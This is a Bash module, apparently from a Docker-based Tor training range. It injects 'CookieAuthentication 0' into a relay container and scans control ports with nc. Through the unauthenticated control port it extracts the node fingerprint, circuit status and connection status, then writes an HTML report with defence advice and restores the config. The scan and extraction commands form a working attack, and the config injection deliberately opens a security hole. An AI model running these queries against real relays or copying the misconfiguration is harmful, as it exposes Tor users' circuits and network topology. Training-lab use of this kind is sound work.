#!/bin/bash
#===============================================================================
# lib/attack/controlscan.sh - Control Port 未授权访问扫描攻击
#===============================================================================

# 全局变量
TARGET_NODE=""
BACKUP_FILE=""

# 清理恢复函数
cleanup_control_attack() {
    if [[ -n "$TARGET_NODE" && -n "$BACKUP_FILE" ]]; then
        echo ""
        echo "[恢复阶段] 靶场还原中..."
        restore_node_config "${TARGET_NODE}" "${BACKUP_FILE}"
    fi
    exit 1
}

# 获取容器对应的宿主机配置文件路径
get_host_config_path() {
    local container="$1"
    docker inspect "$container" --format '{{ range .Mounts }}{{ if eq .Destination "/etc/tor/torrc" }}{{ .Source }}{{ end }}{{ end }}' 2>/dev/null
}

# 随机选择漏洞节点
select_random_target() {
    local candidates=$(docker ps --format '{{.Names}}' | grep -E "^tor-relay[0-9]+$" | grep -v "^tor-exitrelay$" | shuf)
    local target=$(echo "$candidates" | head -1)
    [[ -z "$target" ]] && target="tor-relay1"
    echo "$target"
}

# 制造漏洞节点
deploy_vulnerable_node() {
    local target="${1}"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    
    echo "[准备阶段] 攻击场景准备中..."
    
    if ! docker ps --format '{{.Names}}' | grep -q "^${target}$"; then
        echo "✗ 错误: 容器 ${target} 未运行"
        return 1
    fi
    
    local config_file=$(get_host_config_path "${target}")
    if [[ ! -f "$config_file" ]]; then
        echo "✗ 错误: 找不到配置文件"
        return 1
    fi
    
    TARGET_NODE="${target}"
    BACKUP_FILE="${config_file}.bak.${timestamp}"
    
    echo "    - 备份配置..."
    cp "${config_file}" "${BACKUP_FILE}"
    
    echo "    - 注入漏洞配置..."
    sed -i '/^CookieAuthentication/d' "${config_file}"
    sed -i '/^HashedControlPassword/d' "${config_file}"
    echo "CookieAuthentication 0" >> "${config_file}"
    
    echo "    - 重启服务..."
    docker restart "${target}" > /dev/null 2>&1
    sleep 8
    
    local test_auth=$(docker exec ${target} sh -c '
        { echo "AUTHENTICATE"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>&1 | head -1
    ')
    
    if echo "$test_auth" | grep -q "250 OK"; then
        echo "    ✓ 准备成功"
        return 0
    else
        echo "    ✗ 准备失败"
        restore_node_config "${target}" "${BACKUP_FILE}"
        return 1
    fi
}

# 恢复节点配置
restore_node_config() {
    local target="${1}"
    local backup_file="${2:-${BACKUP_FILE}}"
    
    if [[ ! -f "$backup_file" ]]; then
        echo "    ✗ 备份文件不存在"
        return 1
    fi
    
    local config_file=$(get_host_config_path "${target}")
    cp "${backup_file}" "${config_file}"
    rm -f "${backup_file}"
    
    docker restart "${target}" > /dev/null 2>&1
    sleep 6
    
    echo "    ✓ 还原成功"
    return 0
}

# 扫描所有节点的 Control Port
scan_control_ports() {
    local timestamp=$(date +%Y%m%d_%H%M%S)
    local scan_log="${EVIDENCE_DIR}/control/logs/scan/scan_${timestamp}.txt"
    
    echo "[扫描阶段] 扫描全网 Tor 节点的本地 Control Port..."
    mkdir -p "${EVIDENCE_DIR}/control/logs/scan" "${EVIDENCE_DIR}/control/logs/intel"
    
    local containers=$(docker ps --format '{{.Names}}' | grep -E "^tor-" | sort)
    local vulnerable_found=0
    rm -f /tmp/vulnerable_nodes_list.txt
    
    echo "扫描目标:" | tee -a "${scan_log}"
    echo "$containers" | while read c; do 
        echo "  - $c" 
    done | tee -a "${scan_log}"
    
    echo "" | tee -a "${scan_log}"
    echo "========================================" | tee -a "${scan_log}"
    printf "%-22s %-15s %-14s %-12s\n" "节点" "IP" "端口状态" "认证要求" | tee -a "${scan_log}"
    echo "----------------------------------------" | tee -a "${scan_log}"
    
    for container in $containers; do
        local ip=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ${container})
        local port_status="CLOSED"
        local auth_status="N/A"
        
        local port_test=$(docker exec --user root ${container} nc -zv 127.0.0.1 9051 2>&1)
        if echo "$port_test" | grep -q "open\|succeeded"; then
            port_status="OPEN"
            
            local auth_test=$(docker exec ${container} sh -c '
                { echo "AUTHENTICATE"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>&1 | head -1
            ')
            
            if echo "$auth_test" | grep -q "250 OK"; then
                auth_status="NONE(漏洞!)"
                vulnerable_found=1
                echo "${container}" >> /tmp/vulnerable_nodes_list.txt
            elif echo "$auth_test" | grep -q "515"; then
                auth_status="Required"
            else
                auth_status="Unknown"
            fi
        fi
        
        printf "%-20s %-15s %-10s %-12s\n" "${container}" "${ip}" "${port_status}" "${auth_status}" | tee -a "${scan_log}"
    done
    
    echo "========================================" | tee -a "${scan_log}"
    
    if [[ $vulnerable_found -eq 1 ]]; then
        echo "" | tee -a "${scan_log}"
        echo "⚠️ 发现漏洞节点:" | tee -a "${scan_log}"
        cat /tmp/vulnerable_nodes_list.txt | while read node; do
            echo "  → ${node}" | tee -a "${scan_log}"
        done
        return 0
    else
        echo ""
        echo "✗ 未发现漏洞节点"
        return 1
    fi
}

# 提取单个节点情报
extract_node_intelligence() {
    local target="${1}"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    local intel_file="${EVIDENCE_DIR}/control/logs/intel/intel_${target}_${timestamp}.txt"
    
    echo "    正在提取 ${target} 的情报..." >&2
    
    local fingerprint=$(docker exec ${target} sh -c '
        { echo "AUTHENTICATE"; echo "GETINFO fingerprint"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>/dev/null | grep "fingerprint=" | cut -d= -f2' | tr -d '\n')
    
    local circuits=$(docker exec ${target} sh -c '
        { echo "AUTHENTICATE"; echo "GETINFO circuit-status"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>/dev/null | grep -A50 "circuit-status=" | head -20')
    
    local orconn=$(docker exec ${target} sh -c '
        { echo "AUTHENTICATE"; echo "GETINFO orconn-status"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>/dev/null | grep -A50 "orconn-status=" | head -20')
    
    cat > "${intel_file}" << EOF
=== Tor Control Port 情报提取报告 ===
目标节点: ${target}
提取时间: $(date)
认证状态: 无认证 (CookieAuthentication 0)

[节点指纹]
${fingerprint:-未获取}

[活跃电路 (Circuit Status)]
${circuits:-无}

[OR 连接状态 (邻居节点)]
${orconn:-无}

风险评级: CRITICAL
EOF
    
    echo "    ✓ ${target} 情报已保存" >&2
    echo "${intel_file}"
}

# 生成汇总报告
generate_control_report() {
    local scan_log="$1"
    shift
    local intel_files="$@"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    local report_file="${EVIDENCE_DIR}/control/reports/control_attack_${timestamp}.html"
    
    local total_vuln=$(echo "$intel_files" | wc -w)
    
    local scan_content=$(cat "${scan_log}" 2>/dev/null | sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g')
    
    local intel_details=""
    for f in $intel_files; do
        if [[ -f "$f" ]]; then
            local node_name=$(basename "$f" | sed 's/^intel_//; s/_[0-9]\{8\}_[0-9]\{6\}\.txt$//')
            local content=$(cat "$f" | sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g')
            intel_details="${intel_details}
        <div style='margin: 20px 0; border: 1px solid #ddd; border-radius: 4px;'>
            <div style='background: #f5f5f5; padding: 10px; border-bottom: 1px solid #ddd; font-weight: bold;'>
                📄 ${node_name} 详细情报
            </div>
            <div style='padding: 15px;'>
                <pre style='background: #263238; color: #aed581; padding: 15px; border-radius: 4px; font-family: \"Courier New\", monospace; font-size: 13px; max-height: 300px; overflow-y: auto; margin: 0; white-space: pre; line-height: 1.5;'>${content}</pre>
            </div>
        </div>"
        fi
    done
    
    cat > "${report_file}" << EOF
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>Tor Control Port Attack Report - ${timestamp}</title>
    <style>
        body { font-family: "Segoe UI", "Microsoft YaHei", sans-serif; margin: 0; padding: 0; background: #f0f2f5; }
        .container { max-width: 1000px; margin: 20px auto; background: white; box-shadow: 0 2px 8px rgba(0,0,0,0.1); border-radius: 8px; overflow: hidden; }
        .header { background: linear-gradient(135deg, #d32f2f 0%, #b71c1c 100%); color: white; padding: 30px; text-align: center; }
        .section { padding: 25px 30px; border-bottom: 1px solid #e8e8e8; }
        .section-title { font-size: 20px; color: #d32f2f; font-weight: 600; margin-bottom: 15px; padding-left: 10px; border-left: 4px solid #d32f2f; }
        .info-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin: 20px 0; }
        .info-card { background: #fafafa; padding: 15px; border-radius: 6px; border-left: 3px solid #1976d2; }
        .info-card label { display: block; color: #666; font-size: 12px; margin-bottom: 5px; }
        .info-card value { display: block; font-size: 18px; font-weight: 600; color: #333; }
        .code-block { background: #263238; color: #aed581; font-family: "Courier New", monospace; padding: 15px; border-radius: 4px; font-size: 13px; max-height: 400px; overflow-y: auto; white-space: pre; line-height: 1.5; margin: 0; }
        .defense-list { background: #e8f5e9; border-left: 4px solid #4caf50; padding: 15px 20px; margin: 15px 0; }
        .badge-danger { background: #ffebee; color: #c62828; padding: 4px 12px; border-radius: 12px; font-size: 12px; font-weight: 600; }
        .evidence-box { background: #ffebee; border: 1px solid #ef9a9a; border-radius: 6px; padding: 15px; margin: 15px 0; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔓 Tor Control Port 未授权访问攻击报告</h1>
            <div style="margin-top: 10px; opacity: 0.9;">${timestamp}</div>
        </div>
        <div class="section">
            <div class="section-title">📋 执行摘要</div>
            <div class="info-grid">
                <div class="info-card"><label>发现漏洞节点数</label><value>${total_vuln} 个</value></div>
                <div class="info-card"><label>漏洞类型</label><value>未授权访问</value></div>
                <div class="info-card"><label>风险等级</label><value><span class="badge-danger">CRITICAL</span></value></div>
            </div>
            <div class="evidence-box">
                <strong>⚠️ 安全警示</strong><br>
                本次演练共发现 <strong>${total_vuln}</strong> 个节点的 Control Port 未配置认证，本地攻击者可完全控制这些节点，获取完整网络拓扑和通信路径。
            </div>
        </div>
        <div class="section">
            <div class="section-title">🔍 扫描结果</div>
            <pre class="code-block">${scan_content}</pre>
        </div>
        <div class="section">
            <div class="section-title">📊 详细情报提取</div>
            <p>以下是从各漏洞节点通过未授权 Control Port 提取的详细情报：</p>
            ${intel_details}
        </div>
        <div class="section">
            <div class="section-title">🛡️ 防御方案</div>
            <div class="defense-list">
                <ol>
                    <li><strong>启用 Cookie 认证：</strong>设置 <code>CookieAuthentication 1</code></li>
                    <li><strong>文件权限保护：</strong>确保 cookie 文件权限为 600</li>
                    <li><strong>监听地址限制：</strong>Control Port 仅绑定 127.0.0.1</li>
                    <li><strong>监控警告：</strong>定期检查 Tor 日志中的 "no authentication method" 警告</li>
                </ol>
            </div>
        </div>
    </div>
    <div class="footer" style="background: #fafafa; padding: 20px 30px; text-align: center; color: #999; font-size: 12px; border-top: 1px solid #e8e8e8;">
        <p><strong>Tor-Lab 网络靶场平台</strong> | 基于Docker的匿名网络攻防演练系统</p>
        <p style="margin-top: 8px; font-size: 11px; color: #aaa;">本报告仅供网络安全教学研究使用 | 实验环境：私有隔离网络</p>
    </div>
</body>
</html>
EOF

    echo ""
    echo "=========================================="
    echo "✓ Control Port 攻击演练完成"
    echo "=========================================="
    echo "HTML报告: file://${PWD}/${report_file}"
    echo "扫描日志: file://${PWD}/${scan_log}"
    echo ""
    echo "原始情报文件（含指纹、电路、邻居信息）:"
    for f in $intel_files; do
        if [[ -f "$f" ]]; then
            echo "  - ${f}"
        fi
    done
    echo "=========================================="
}

# 主入口函数
attack_controlscan() {
    local specified_target="${1:-${ATTACK_TARGET}}"
    local duration="${2:-${ATTACK_DURATION:-60}}"
    
    if [[ -z "$TARGET_NODE" ]]; then
        trap cleanup_control_attack SIGINT SIGTERM ERR
    fi
    
    echo "[攻击场景] Tor Control Port 未授权访问扫描"
    echo "=========================================="
    
    mkdir -p "${EVIDENCE_DIR}/control/logs/scan" "${EVIDENCE_DIR}/control/logs/intel" "${EVIDENCE_DIR}/control/reports"
    rm -f /tmp/vulnerable_nodes_list.txt
    
    local target=""
    if [[ -n "$specified_target" ]]; then
        target="$specified_target"
    else
        target=$(select_random_target)
    fi
    
    if ! deploy_vulnerable_node "${target}"; then
        trap - SIGINT SIGTERM ERR 2>/dev/null || true
        exit 1
    fi
    
    if ! scan_control_ports; then
        echo "✗ 扫描未发现漏洞节点"
        restore_node_config "${target}"
        trap - SIGINT SIGTERM ERR 2>/dev/null || true
        exit 1
    fi
    
    echo ""
    echo "[利用阶段] 提取漏洞节点情报..."
    local all_intel_files=""
    while read vuln_node; do
        local intel_file=$(extract_node_intelligence "${vuln_node}")
        if [[ -f "$intel_file" ]]; then
            all_intel_files="${all_intel_files} ${intel_file}"
        fi
    done < /tmp/vulnerable_nodes_list.txt
    
    local latest_scan=$(ls -t ${EVIDENCE_DIR}/control/logs/scan/scan_*.txt 2>/dev/null | head -1)
    
    generate_control_report "${latest_scan}" ${all_intel_files}
    
    echo ""
    echo "[恢复阶段] 靶场还原中..."
    restore_node_config "${target}"
    trap - SIGINT SIGTERM ERR 2>/dev/null || true
    
    echo ""
    echo "[验证阶段] 确认漏洞已修复..."
    sleep 2
    local verify=$(docker exec ${target} sh -c '
        { echo "AUTHENTICATE"; echo "QUIT"; } | nc -q 1 127.0.0.1 9051 2>&1 | head -1
    ')
    
    if echo "$verify" | grep -q "515"; then
        echo "    ✓ 漏洞已修复"
    else
        echo "    ! 验证延迟，请稍后检查"
    fi
    
    rm -f /tmp/vulnerable_nodes_list.txt
}
